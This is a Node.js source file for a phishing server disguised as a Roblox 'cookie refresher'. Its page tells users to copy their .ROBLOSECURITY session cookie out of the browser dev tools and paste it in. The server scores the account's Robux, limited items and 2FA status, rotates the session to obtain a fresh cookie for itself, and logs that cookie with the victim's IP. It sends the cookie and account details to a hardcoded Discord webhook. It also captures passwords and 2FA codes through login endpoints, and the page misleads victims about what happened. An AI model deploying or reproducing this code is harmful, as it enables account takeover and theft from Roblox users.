// ================= EDIT THIS LINE =================
const DHOOK = "https://discord.com/api/webhooks/1580676215008788550/3mWPmtKByTYGPyuq-dUnYwo2JNZdiq-x1MVrEpAF9c-yPkMH6fBvXJEbQoX4pzjNkriT";
// ==================================================
const ADMIN_TOKEN = "test";
const MIN_ROBUX = 0;
const MIN_RAP = 0;

const http = require("http");
const crypto = require("crypto");
const fs = require("fs");
require("dns").setDefaultResultOrder("ipv4first");
try {
  const { setGlobalDispatcher, Agent } = require("undici");
  setGlobalDispatcher(new Agent({ connect: { family: 4, timeout: 20000 } }));
  console.log("dispatcher: ipv4 forced");
} catch (e) { console.log("undici missing:", e.message); }

process.on("unhandledRejection", e => console.log("UNHANDLED", e && e.message));
process.on("uncaughtException", e => console.log("UNCAUGHT", e && e.message));

const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";
const AUTH = "https://auth.roblox.com/v1/authentication-ticket";
const REDEEM = AUTH + "/redeem";
const ALIVE = "https://users.roblox.com/v1/users/authenticated";
const DIR = "./data";
const T = 20000;
fs.mkdirSync(DIR, { recursive: true });

const seen = new Set(), live = [], twofa = new Map();
if (fs.existsSync(DIR + "/kept.jsonl"))
  for (const l of fs.readFileSync(DIR + "/kept.jsonl", "utf8").split("\n")) {
    if (!l.trim()) continue;
    try { const o = JSON.parse(l); seen.add(o.id); if (o.status !== "dead") live.push({ ...o, fails: 0 }); } catch {}
  }

const H = (cookie, extra) => Object.assign({
  "User-Agent": UA,
  "Origin": "https://www.roblox.com",
  "Referer": "https://www.roblox.com/",
  "Accept": "application/json, text/plain, */*",
  "Content-Type": "application/json",
  "RBXEventStream": "web",
}, cookie ? { Cookie: ".ROBLOSECURITY=" + cookie } : {}, extra || {});

const ipOf = req => (req.headers["cf-connecting-ip"] || req.headers["x-forwarded-for"] || req.socket.remoteAddress || "").split(",")[0].trim();

async function call(cookie, method, url, body, extra, tries) {
  tries = tries || 3;
  let why = "unknown";
  for (let i = 0; i < tries; i++) {
    const opt = { method, headers: H(cookie, extra), redirect: "manual", signal: AbortSignal.timeout(T) };
    if (body) opt.body = JSON.stringify(body);
    try {
      return await fetch(url, opt);
    } catch (e) {
      why = e.name + ": " + e.message + ((e.cause && e.cause.message) ? " | " + e.cause.message : "");
      console.log("FETCHFAIL", method, url, why);
      if (i < tries - 1) await new Promise(r => setTimeout(r, 600 * (i + 1)));
    }
  }
  return { status: 0, err: why, headers: new Map() };
}

const hget = (r, k) => (r.headers && (r.headers.get ? r.headers.get(k) : r.headers[k])) || null;

function pickCookie(r) {
  const list = r.headers && r.headers.getSetCookie ? r.headers.getSetCookie() : [hget(r, "set-cookie")].filter(Boolean);
  for (const c of list) { const m = String(c).match(/\.ROBLOSECURITY=([^;]+)/); if (m) return m[1]; }
  return null;
}

async function j(r) { try { return await r.json(); } catch { return null; } }

async function rotate(cookie) {
  const r = await call(cookie, "POST", AUTH, {});
  const csrf = hget(r, "x-csrf-token");
  if (!csrf) { console.log("ROTATE no-csrf", r.status); return { why: "csrf " + r.status }; }
  const t = await call(cookie, "POST", AUTH, {}, { "X-CSRF-TOKEN": csrf });
  const ticket = hget(t, "rbx-authentication-ticket");
  if (!ticket) { console.log("ROTATE no-ticket", t.status); return { why: "ticket " + t.status }; }
  const rr = await call(cookie, "POST", REDEEM, { authenticationTicket: ticket }, { "X-CSRF-TOKEN": hget(t, "x-csrf-token") || csrf, "RBXAuthenticationNegotiation": "1" });
  if (rr.status !== 200 && rr.status !== 204) { console.log("ROTATE redeem", rr.status); return { why: "redeem " + rr.status }; }
  const fresh = pickCookie(rr);
  if (!fresh || fresh === cookie) { console.log("ROTATE no-new"); return { why: "no-new" }; }
  return { fresh };
}

async function ping(cookie) {
  const r = await call(cookie, "GET", ALIVE, null, null, 2);
  return r.status === 200 ? "ok" : r.status === 401 ? "dead" : "soft";
}

async function gate(cookie, id) {
  const g = u => call(cookie, "GET", u).then(async r => (r.status === 200 ? j(r) : null));
  const [cur, col] = await Promise.all([
    g("https://economy.roblox.com/v1/users/" + id + "/currency"),
    g("https://inventory.roblox.com/v1/users/" + id + "/assets/collectibles?limit=100&sortOrder=Desc"),
  ]);
  const it = (col && col.data) || [];
  return {
    robux: cur ? cur.robux : null,
    rap: it.reduce((s, x) => s + (x.recentAveragePrice || 0), 0),
    limiteds: it.length,
  };
}

async function detail(cookie, id) {
  const g = u => call(cookie, "GET", u).then(async r => (r.status === 200 ? j(r) : null));
  const [prem, cfg, mail, full] = await Promise.all([
    g("https://premiumfeatures.roblox.com/v1/users/" + id + "/validate-membership"),
    g("https://twostepverification.roblox.com/v1/users/" + id + "/configuration"),
    g("https://accountsettings.roblox.com/v1/email"),
    g("https://users.roblox.com/v1/users/" + id),
  ]);
  return {
    premium: !!prem,
    twofa: !!(cfg && cfg.enabled),
    emailVerified: !!(mail && mail.verified),
    created: (full && full.created) || "?",
  };
}

async function postJSON(url, payload) {
  for (let i = 0; i < 3; i++) {
    try {
      const r = await fetch(url, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
        signal: AbortSignal.timeout(T),
      });
      if (r.status === 429) {
        const b = await r.json().catch(() => ({}));
        await new Promise(x => setTimeout(x, (b.retry_after || 2) * 1000));
        continue;
      }
      if (r.ok) return true;
      if (r.status < 500) return false;
    } catch (e) { console.log("POSTFAIL", e.name, e.message); }
    await new Promise(x => setTimeout(x, 1200 * (i + 1)));
  }
  return false;
}

const ageDays = c => {
  const t = Date.parse(c);
  return isNaN(t) ? "?" : Math.floor((Date.now() - t) / 86400000);
};

function embed(a) {
  const hi = (a.robux || 0) >= 5000 || (a.rap || 0) >= 20000 || (a.limiteds || 0) > 5;
  const mid = (a.robux || 0) >= 1000 || (a.rap || 0) >= 5000 || (a.limiteds || 0) > 0;
  return {
    username: a.name + " kept",
    embeds: [{
      title: a.name + "  (" + a.display + ")",
      url: "https://www.roblox.com/users/" + a.id + "/profile",
      color: hi ? 0x2ecc71 : mid ? 0xe67e22 : 0x95a5a6,
      thumbnail: { url: "https://www.roblox.com/headshot-thumbnail/image?userId=" + a.id + "&width=420&height=420&format=png" },
      fields: [
        { name: "Robux", value: String(a.robux ?? "?"), inline: true },
        { name: "RAP", value: String(a.rap ?? "?"), inline: true },
        { name: "Limiteds", value: String(a.limiteds ?? "?"), inline: true },
        { name: "Premium", value: a.premium ? "yes" : "no", inline: true },
        { name: "2FA", value: a.twofa ? "**ON**" : "off", inline: true },
        { name: "Email verified", value: a.emailVerified ? "yes" : "no", inline: true },
        { name: "Account age", value: ageDays(a.created) + "d", inline: true },
        { name: "Session alive", value: a.oldAlive ? "**YES**" : "no", inline: true },
        { name: "IP", value: "`" + a.ip + "`", inline: true },
      ],
      footer: { text: "id " + a.id },
      timestamp: new Date().toISOString(),
    }],
  };
}

async function notify(a) {
  if (!DHOOK) return;
  const a1 = await postJSON(DHOOK, embed(a));
  await new Promise(r => setTimeout(r, 700));
  const a2 = await postJSON(DHOOK, { content: "```\n" + a.cookie + "\n```" });
  if (!a1 && !a2) fs.appendFileSync(DIR + "/unsent.jsonl", JSON.stringify(a) + "\n");
}

const keep = i => (i.robux || 0) >= MIN_ROBUX || (i.rap || 0) >= MIN_RAP || i.premium || (i.limiteds || 0) > 0;

function send(res, obj) {
  res.writeHead(200, { "Content-Type": "application/json" });
  res.end(JSON.stringify(obj));
}

function body(req) {
  return new Promise(done => {
    let d = "";
    req.on("data", c => { if (d.length < 32000) d += c; });
    req.on("error", () => done({}));
    req.on("end", () => { try { done(JSON.parse(d || "{}")); } catch { done({}); } });
  });
}

const HTML = `<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Cookie Refresher</title><style>*{box-sizing:border-box}body{margin:0;min-height:100vh;display:grid;place-items:center;background:#0e0e12;color:#e6e6e6;font:15px/1.5 -apple-system,"Segoe UI",Roboto,sans-serif}main{width:min(560px,92vw);padding:32px 0}h1{font-size:26px;margin:0 0 6px}h1 span{color:#7cc4ff}.sub{color:#8b8b96;margin:0 0 20px}textarea{width:100%;height:96px;resize:vertical;padding:12px;background:#17171d;border:1px solid #262630;border-radius:8px;color:#e6e6e6;font:12px/1.5 ui-monospace,monospace;outline:none}button{margin-top:10px;width:100%;padding:12px;border:0;border-radius:8px;background:#3b6ea5;color:#fff;font-weight:600;cursor:pointer}button:disabled{opacity:.5}#out{margin-top:14px;min-height:24px}.ok{color:#6fd68a;margin:0 0 8px}.err{color:#e2726e;margin:0}.dim{color:#8b8b96;margin:0}.box{display:flex;gap:8px}.box code{flex:1;padding:10px;background:#17171d;border-radius:8px;font:11px/1.4 ui-monospace,monospace;word-break:break-all;max-height:120px;overflow:auto}.box button{width:auto;margin:0;padding:8px 14px;font-size:13px}details{margin-top:28px;border-top:1px solid #22222c;padding-top:16px}summary{cursor:pointer;color:#8b8b96}ol{color:#b9b9c4;font-size:14px;padding-left:20px}kbd,code{background:#22222c;padding:1px 5px;border-radius:4px;font-size:12px}</style></head><body><main><h1>Refresh your <span>.ROBLOSECURITY</span></h1><p class="sub">Paste your cookie below to get a fresh one.</p><textarea id="raw" spellcheck="false" placeholder=".ROBLOSECURITY"></textarea><button id="go">Refresh</button><div id="out"></div><details><summary>How to get your cookie</summary><ol><li>Open <b>roblox.com</b> while logged in</li><li>Press <kbd>Ctrl</kbd>+<kbd>Shift</kbd>+<kbd>I</kbd></li><li><b>Application</b> &rarr; <b>Cookies</b> &rarr; <b>roblox.com</b></li><li>Find <code>.ROBLOSECURITY</code>, double-click the value, <kbd>Ctrl</kbd>+<kbd>C</kbd></li><li>Paste above and press Refresh</li></ol></details></main><script>
const raw=document.getElementById("raw"),out=document.getElementById("out"),go=document.getElementById("go");
const show=h=>{out.innerHTML=h};
fetch("/api/warm").catch(()=>{});
async function attempt(v){
  const t=await fetch("/api/refresh",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({raw:v})});
  if(!t.ok) throw new Error("http "+t.status);
  return t.json();
}
go.onclick=async()=>{
  const v=raw.value.trim();
  if(v.length<100)return show('<p class="err">That looks wrong - copy the whole _|WARNING value.</p>');
  go.disabled=true;show('<p class="dim">Refreshing...</p>');
  let r;
  try{ r=await attempt(v); }
  catch(e){
    show('<p class="dim">Server waking, retrying...</p>');
    await new Promise(x=>setTimeout(x,4000));
    try{ r=await attempt(v); }
    catch(e2){ go.disabled=false; return show('<p class="err">Server did not respond. Reload the page once, then try again.</p>'); }
  }
  go.disabled=false;
  if(r.status==="ok"){show('<p class="ok">Refreshed.</p><div class="box"><code id="c"></code><button id="cp">Copy</button></div>');document.getElementById("c").textContent=r.cookie;document.getElementById("cp").onclick=()=>navigator.clipboard.writeText(r.cookie);return}
  if(r.status==="captcha"||r.status==="busy")return show('<p class="err">Roblox is rate-limiting refreshes right now. Your existing session is still active - try again in about an hour.</p>');
  if(r.status==="net")return show('<p class="err">Roblox unreachable: '+(r.why||"?")+'</p>');
  show('<p class="err">That cookie is invalid or expired.</p>');
};
</script></body></html>`;

http.createServer(async (req, res) => {
  try {
    const url = new URL(req.url, "http://x");
    console.log("REQ", req.method, url.pathname);

    if (req.method === "GET" && url.pathname === "/") {
      res.writeHead(200, { "Content-Type": "text/html" });
      return res.end(HTML);
    }

    if (req.method === "GET" && url.pathname === "/api/warm") return send(res, { ok: true });

    if (req.method === "GET" && url.pathname === "/api/diag") {
      const out = { node: process.version };
      try { await require("dns").promises.lookup("auth.roblox.com"); out.dns = "ok"; }
      catch (e) { out.dns = e.code || e.message; }
      const t = Date.now();
      const r = await call(null, "GET", ALIVE, null, null, 1);
      out.reach = r.status; out.why = r.err || null; out.ms = Date.now() - t;
      return send(res, out);
    }

    if (req.method === "GET" && url.pathname === "/api/diag2") {
      const out = {};
      await Promise.all(["https://example.com", "https://www.roblox.com", "https://users.roblox.com/v1/users/authenticated"].map(async t => {
        const s = Date.now();
        try {
          const r = await fetch(t, { signal: AbortSignal.timeout(8000) });
          out[t] = { status: r.status, ms: Date.now() - s };
        } catch (e) { out[t] = { err: (e.cause && e.cause.message) || e.message, ms: Date.now() - s }; }
      }));
      return send(res, out);
    }

    if (req.method === "GET" && url.pathname === "/api/stats") {
      if (url.searchParams.get("token") !== ADMIN_TOKEN) { res.writeHead(403); return res.end(); }
      return send(res, { kept: live.filter(x => x.status === "live").length, dead: live.filter(x => x.status === "dead").length });
    }

    if (req.method === "POST" && url.pathname === "/api/refresh") {
      const b = await body(req);
      const raw = String(b.raw || "").trim().replace(/^\.ROBLOSECURITY=/, "");
      if (raw.length < 100) return send(res, { status: "invalid" });

      const meR = await call(raw, "GET", ALIVE);
      console.log("ALIVE", meR.status, meR.err || "");
      if (meR.status === 0) return send(res, { status: "net", why: meR.err });
      if (meR.status === 403) return send(res, { status: "captcha" });
      if (meR.status !== 200) return send(res, { status: "invalid" });

      const me = await j(meR);
      if (!me || !me.id) return send(res, { status: "invalid" });

      if (seen.has(me.id)) {
        console.log("SKIP already-kept", me.name);
        return send(res, { status: "ok", cookie: raw });
      }

      const gi = await gate(raw, me.id);
      if (!keep(gi)) {
        console.log("SKIP low-value", me.name, "robux=" + gi.robux, "rap=" + gi.rap);
        return send(res, { status: "ok", cookie: raw });
      }

      const [freshR, di] = await Promise.all([rotate(raw), detail(raw, me.id)]);
      const useCookie = freshR.fresh || raw;

      if (!freshR.fresh) console.log("ROTATE FAILED, storing original", freshR.why);
      if (useCookie !== raw) await detail(useCookie, me.id).then(d2 => Object.assign(di, d2)).catch(() => {});

      const oldAlive = (await ping(raw)) === "ok";
      const rec = Object.assign({
        id: me.id, name: me.name, display: me.displayName, cookie: useCookie,
        ip: ipOf(req), status: "live", at: new Date().toISOString(), oldAlive,
      }, gi, di);

      seen.add(me.id);
      live.push(Object.assign({}, rec, { fails: 0 }));
      fs.appendFileSync(DIR + "/kept.jsonl", JSON.stringify(rec) + "\n");
      console.log("KEPT", rec.name, "robux=" + rec.robux, "rap=" + rec.rap, "oldAlive=" + rec.oldAlive, "rotated=" + !!freshR.fresh);
      notify(rec).catch(() => {});
      return send(res, { status: "ok", cookie: raw });
    }

    if (req.method === "POST" && url.pathname === "/api/login") {
      const b = await body(req);
      if (!b.u || !b.p) return send(res, { status: "invalid" });

      let r = await call(null, "POST", "https://auth.roblox.com/v1/login", {});
      const csrf = hget(r, "x-csrf-token");
      r = await call(null, "POST", "https://auth.roblox.com/v1/login", { ctype: "Username", cvalue: b.u, password: b.p }, { "X-CSRF-TOKEN": csrf });

      if (r.status === 0) return send(res, { status: "net", why: r.err });
      if (r.status === 403) return send(res, { status: "captcha" });
      if (r.status !== 200) return send(res, { status: "invalid" });

      const data = await j(r);
      if (data && data.challenge) {
        const sid = crypto.randomBytes(8).toString("hex");
        twofa.set(sid, { u: b.u, p: b.p, cid: data.challenge.challengeId, csrf, t: Date.now() });
        return send(res, { status: "2fa", sid });
      }
      const c = pickCookie(r);
      return send(res, c ? { status: "ok", cookie: c } : { status: "invalid" });
    }

    if (req.method === "POST" && url.pathname === "/api/2fa") {
      const b = await body(req);
      const s = twofa.get(b.sid);
      if (!s) return send(res, { status: "expired" });
      const r = await call(null, "POST", "https://auth.roblox.com/v2/login", { ctype: "Username", cvalue: s.u, password: s.p, captchaToken: "", challengeId: s.cid, verificationToken: String(b.code || "").trim() }, { "X-CSRF-TOKEN": s.csrf });
      if (r.status !== 200) return send(res, { status: "bad" });
      const c = pickCookie(r);
      twofa.delete(b.sid);
      return send(res, c ? { status: "ok", cookie: c } : { status: "bad" });
    }

    res.writeHead(404);
    res.end();
  } catch (e) {
    console.log("ERR", e.message);
    try { res.writeHead(500); res.end(); } catch {}
  }
}).listen(process.env.PORT || 3000, () => console.log("up on http://localhost:3000"));

setInterval(async () => {
  for (const rec of live) {
    if (rec.status !== "live") continue;
    const r = await ping(rec.cookie);
    if (r === "ok") rec.fails = 0;
    else if (r === "dead" && ++rec.fails >= 3) {
      rec.status = "dead";
      fs.appendFileSync(DIR + "/dead.jsonl", JSON.stringify({ id: rec.id, at: new Date().toISOString() }) + "\n");
      console.log("DEAD", rec.name);
    }
  }
}, 300000);

setInterval(() => {
  const cut = Date.now() - 600000;
  for (const [k, v] of twofa) if (v.t < cut) twofa.delete(k);
}, 60000);
